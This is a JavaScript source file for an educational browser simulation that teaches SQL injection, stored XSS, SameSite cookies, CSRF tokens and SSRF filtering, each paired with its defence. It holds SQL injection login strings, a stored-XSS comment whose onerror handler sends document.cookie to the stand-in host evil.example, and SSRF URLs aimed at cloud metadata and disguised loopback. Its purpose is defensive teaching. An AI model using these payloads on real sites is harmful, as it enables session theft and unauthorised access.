/* VisualCS simulation — web application security: a login query tokenised and evaluated against a 3-user table (concatenated vs parameterised), raw vs encoded comment HTML, SameSite cookie decisions, an HMAC CSRF token check and resolve-then-check SSRF filtering (slider: login input), from VCS.secb */
(function () {
  const VCS = window.VCS;
  VCS.defineSim('web-application-security', function (kit) {
    const B = VCS.secb, plot = VCS.plot;
    const head = kit.h('div', { class: 'ht-head' }); kit.stage.appendChild(head);
    const cv = plot.canvas(kit.stage, 1000, 440, 'Web application attacks and defences');
    const calc = kit.h('div', { class: 'calc ht-calc' }); kit.stage.appendChild(calc);
    const ctrl = kit.h('div', { class: 'sim-row' }); kit.below.appendChild(ctrl);
    const BLUE = '#2563eb', GREEN = '#16a34a', RED = '#dc2626', AMBER = '#d97706', PURPLE = '#7c3aed', GREY = '#64748b';
    const INPUTS = ['river', "' OR '1'='1' --", "admin' --", "O'Brien"], PW = ['blue-kettle-42', 'anything', 'anything', 'anything'];
    let SEL = 1;
    function build() {
      const f = [], name = INPUTS[SEL], pw = PW[SEL], c = B.loginConcat(name, pw), p = B.loginParam(name, pw);
      f.push({ s: 0, kind: 'sql', r: c, name, mode: 'concat', step: 0, t: `concatenated: ${c.sql}`, x: 'The input is pasted into the SQL text before parsing.' });
      f.push({ s: 0, kind: 'sql', r: c, name, mode: 'concat', step: 1, t: c.error ? `parse error: ${c.error} — the quote in the input broke the statement (the attacker learns it is injectable)` : `parsed WHERE: ${c.tree}${c.comment ? ' · ignored comment: ' + c.comment : ''} → ${c.rows.length} of 3 rows`, x: 'Whatever the parser reads as code, the input controls.' });
      f.push({ s: 1, kind: 'sql', r: p, name, mode: 'param', step: 1, t: `parameterised: ${p.sql} · bound ${p.tree} → ${p.rows.length} row${p.rows.length === 1 ? '' : 's'}`, x: 'The SQL is parsed first; the input can only ever be one value.' });
      const cm = 'nice post<img src=x onerror="fetch(\'//evil.example/?c=\'+document.cookie)">';
      f.push({ s: 2, kind: 'xss', cm, enc: B.escapeHtml(cm), t: 'stored comment rendered raw: the browser builds an img element, the image fails to load, onerror runs and sends document.cookie away', x: 'Every reader of the page runs the attacker’s script.' });
      f.push({ s: 2, kind: 'xss', cm, enc: B.escapeHtml(cm), done: true, t: 'encoded for the HTML body: < > " \' & become entities, so the browser shows the text and builds no element', x: 'Encode on output for the exact context; add a nonce-based CSP as a second layer.' });
      f.push({ s: 3, kind: 'same', t: 'evil.example auto-submits a form to bank.example/transfer: only SameSite=None cookies go with the cross-site POST', x: 'Lax still sends cookies on top-level GET links, so GET must never change state.' });
      f.push({ s: 4, kind: 'csrf', tok: B.csrfToken('sid-7f3a'), t: `token = HMAC(server key, session ID) = ${B.csrfToken('sid-7f3a')}: the real form carries it; the forged form cannot read it → 403`, x: 'The same-origin policy stops evil.example from reading the token out of bank.example’s page.' });
      const urls = ['https://images.example/cat.png', 'http://169.254.169.254/latest/meta-data/', 'http://2130706433/admin', 'http://internal.example/', 'http://sneaky.example/', 'http://172.32.0.1/'];
      f.push({ s: 5, kind: 'ssrf', urls, res: urls.map(B.ssrfCheck), t: 'resolve every host, then refuse loopback, private and link-local addresses; connect to the same address you checked', x: '2130706433 is 127.0.0.1 written as one integer; sneaky.example resolves to 127.0.0.1.', end: true });
      return f;
    }
    function render(i, fr) {
      cv.clear(); const ctx = cv.ctx, th = plot.theme();
      if (fr.kind === 'sql') {
        const r = fr.r, safe = fr.mode === 'param';
        plot.label(ctx, safe ? 'SELECT * FROM users WHERE name = ? AND pw_hash = ?' : 'SELECT * FROM users WHERE', 40, 40, { size: 15, weight: 800, mono: true, color: th.text });
        // token strip
        let x = 40; const y = 70, toks = safe ? [{ k: 'id', v: 'name' }, { k: '=' }, { k: 'bound', v: fr.name }, { k: 'AND' }, { k: 'id', v: 'pw_hash' }, { k: '=' }, { k: 'bound', v: r.params[1] }] : r.tokens;
        toks.forEach(t => {
          const s = t.k === 'str' ? "'" + t.v + "'" : t.k === 'bound' ? '⟨' + t.v + '⟩' : t.v != null ? t.v : t.k, w = Math.min(Math.min(s.length, 59) * 8.2 + 16, 520);
          const c = t.k === 'comment' ? GREY : t.k === 'bound' ? GREEN : t.k === 'str' ? BLUE : t.k === 'AND' || t.k === 'OR' ? (t.k === 'OR' && !safe ? RED : PURPLE) : AMBER;
          if (x + w > 960) x = 40;
          ctx.fillStyle = VCS.rgba(c, 0.14); ctx.fillRect(x, y, w, 30); ctx.strokeStyle = c; ctx.lineWidth = 1.5; ctx.strokeRect(x, y, w, 30);
          plot.label(ctx, s.length > 60 ? s.slice(0, 58) + '…' : s, x + w / 2, y + 20, { size: 13, mono: true, align: 'center', weight: 700, color: t.k === 'comment' ? th.muted : th.text }); x += w + 6;
        });
        plot.label(ctx, 'tokens: string · keyword · identifier/operator · comment (ignored) · bound value', 40, 122, { size: 12, color: th.muted });
        if (fr.step >= 1) {
          if (r.error) { plot.label(ctx, '⚠ ' + r.error, 500, 200, { size: 22, weight: 800, align: 'center', color: RED }); plot.label(ctx, 'error-based probing: the attacker now knows the input reaches the SQL parser', 500, 235, { size: 14, align: 'center', color: th.muted }); }
          else {
            plot.label(ctx, 'WHERE ' + r.tree, 40, 165, { size: 14, weight: 800, mono: true, color: safe ? GREEN : r.rows.length > 1 ? RED : th.text });
            const rows = [['id', 'name', 'pw_hash', 'role', 'match']].concat(B.USERS.map(u => [u.id, u.name, u.pw_hash, u.role, r.rows.includes(u) ? '✔' : '✘']));
            plot.table(ctx, 120, 200, rows, { colW: [60, 140, 220, 120, 90], rowH: 40, head: true, size: 14, fill: (a, b) => a > 0 && rows[a][4] === '✔' ? VCS.rgba(safe ? GREEN : RED, 0.18) : null });
            plot.label(ctx, `${r.rows.length} row${r.rows.length === 1 ? '' : 's'} → ${r.rows.length ? 'logged in as ' + r.rows[0].name : 'login refused'}`, 500, 395, { size: 18, weight: 800, align: 'center', color: r.rows.length && !(SEL === 0) ? RED : GREEN });
          }
        }
        head.innerHTML = `<span class="ht-pill">SQL</span><span class="ht-pill ${safe ? 'g' : 'r'}">${safe ? 'parameterised' : 'concatenated'}</span>`;
      } else if (fr.kind === 'xss') {
        const panel = (x, title, html, c, runs) => {
          plot.label(ctx, title, x, 40, { size: 15, weight: 800, color: c });
          ctx.strokeStyle = c; ctx.lineWidth = 2; ctx.strokeRect(x, 55, 440, 170);
          const chunks = html.match(/.{1,40}/g); chunks.forEach((s, k) => plot.label(ctx, s, x + 12, 85 + k * 24, { size: 13, mono: true, color: th.text }));
          const tags = B.tagsIn(html);
          plot.label(ctx, tags.length ? `parsed elements: <${tags[0].tag}> with ${tags[0].handlers.join(', ')}` : 'parsed elements: none (plain text)', x, 255, { size: 14, weight: 700, color: th.text });
          plot.label(ctx, runs ? '✘ script runs in every reader’s browser' : '✔ shown as text, no script', x, 290, { size: 16, weight: 800, color: runs ? RED : GREEN });
        };
        panel(40, 'raw HTML (template inserts the comment as-is)', fr.cm, RED, B.runsScript(fr.cm));
        if (fr.done) panel(520, 'HTML-encoded output', fr.enc, GREEN, B.runsScript(fr.enc));
        plot.label(ctx, 'Content-Security-Policy: script-src \'nonce-…\' \'strict-dynamic\'; object-src \'none\'; base-uri \'none\'', 500, 360, { size: 13, mono: true, align: 'center', color: th.muted });
        plot.label(ctx, 'a strict CSP blocks inline handlers even if encoding is missed', 500, 385, { size: 13, align: 'center', color: th.muted });
        head.innerHTML = '<span class="ht-pill">XSS</span><span class="ht-pill r">stored</span>';
      } else if (fr.kind === 'same') {
        const cases = [['cross-site POST (hidden form)', { from: 'evil.example', to: 'bank.example', method: 'POST', topLevel: true }], ['cross-site GET link (top-level)', { from: 'evil.example', to: 'bank.example', method: 'GET', topLevel: true }], ['cross-site img / fetch', { from: 'evil.example', to: 'bank.example', method: 'GET', topLevel: false }], ['same-site POST (app.bank.example)', { from: 'app.bank.example', to: 'bank.example', method: 'POST', topLevel: false }]];
        const vals = ['Strict', 'Lax', 'None'], rows = [['request to bank.example', ...vals.map(v => 'SameSite=' + v)]].concat(cases.map(([n, r]) => [n, ...vals.map(v => B.cookieSent({ sameSite: v, secure: true }, r).sent ? 'sent' : 'not sent')]));
        plot.table(ctx, 60, 60, rows, { colW: [340, 180, 180, 180], rowH: 56, head: true, size: 14, mono: false, fill: (a, b) => a > 0 && b > 0 ? (rows[a][b] === 'sent' && a < 4 ? VCS.rgba(RED, 0.2) : VCS.rgba(GREEN, 0.1)) : null });
        plot.label(ctx, 'red = cookie rides along with a request another site started', 500, 375, { size: 14, align: 'center', color: RED });
        plot.label(ctx, '“site” = scheme + registrable domain: app.bank.example and bank.example are the same site', 500, 402, { size: 13, align: 'center', color: th.muted });
        head.innerHTML = '<span class="ht-pill">CSRF</span><span class="ht-pill b">SameSite</span>';
      } else if (fr.kind === 'csrf') {
        const box = (x, y, w, h, t1, t2, c) => { ctx.fillStyle = VCS.rgba(c, 0.12); ctx.fillRect(x, y, w, h); ctx.strokeStyle = c; ctx.lineWidth = 2; ctx.strokeRect(x, y, w, h); plot.label(ctx, t1, x + w / 2, y + 30, { size: 16, weight: 800, align: 'center', color: th.text }); plot.label(ctx, t2, x + w / 2, y + 56, { size: 12, mono: true, align: 'center', color: th.muted }); };
        box(40, 50, 300, 80, 'form served by bank.example', 'csrf=' + fr.tok.slice(0, 16) + '…', GREEN);
        box(40, 250, 300, 80, 'forged form on evil.example', 'csrf = ? (cannot read it)', RED);
        box(640, 150, 320, 90, 'bank.example server', 'HMAC(key, sid) == csrf ?', BLUE);
        plot.arrow(ctx, 340, 90, 640, 180, GREEN, { w: 2.5, label: 'POST + cookie + token' }); plot.arrow(ctx, 340, 290, 640, 215, RED, { w: 2.5, label: 'POST + cookie, no token' });
        plot.label(ctx, '200 ✔', 800, 290, { size: 20, weight: 800, align: 'center', color: GREEN }); plot.label(ctx, '403 ✘ forged', 800, 320, { size: 20, weight: 800, align: 'center', color: RED });
        plot.label(ctx, 'compare tokens in constant time; also check the Origin / Sec-Fetch-Site header', 500, 400, { size: 13, align: 'center', color: th.muted });
        head.innerHTML = '<span class="ht-pill">CSRF</span><span class="ht-pill g">token</span>';
      } else {
        const rows = [['URL', 'resolved IP', 'verdict']].concat(fr.urls.map((x, k) => [x.length > 42 ? x.slice(0, 40) + '…' : x, fr.res[k].ip || '—', fr.res[k].ok ? 'fetch' : 'blocked: ' + (fr.res[k].ip ? /\((.*)\)$/.exec(fr.res[k].why)[1] : fr.res[k].why)]));
        plot.table(ctx, 40, 40, rows, { colW: [400, 170, 350], rowH: 46, head: true, size: 13, fill: (a, b) => a > 0 && b === 2 ? VCS.rgba(fr.res[a - 1].ok ? GREEN : RED, 0.18) : null });
        plot.label(ctx, 'blocked: 0/8 · 10/8 · 127/8 · 169.254/16 · 172.16/12 · 192.168/16 (and IPv6 equivalents)', 500, 385, { size: 13, align: 'center', color: th.muted });
        plot.label(ctx, 'check the address you actually connect to (DNS can change between check and fetch)', 500, 410, { size: 13, align: 'center', color: th.muted });
        head.innerHTML = '<span class="ht-pill">SSRF</span><span class="ht-pill b">resolve → check → connect</span>';
      }
      calc.textContent = fr.t;
    }
    kit.slider(ctrl, 'login input', 0, 3, 1, SEL, v => { SEL = Math.round(v); kit.setFrames(build(), true); }, v => ['river (honest)', "' OR '1'='1' --", "admin' --", "O'Brien"][Math.round(v)]);
    return { frames: build(), render };
  });
})();
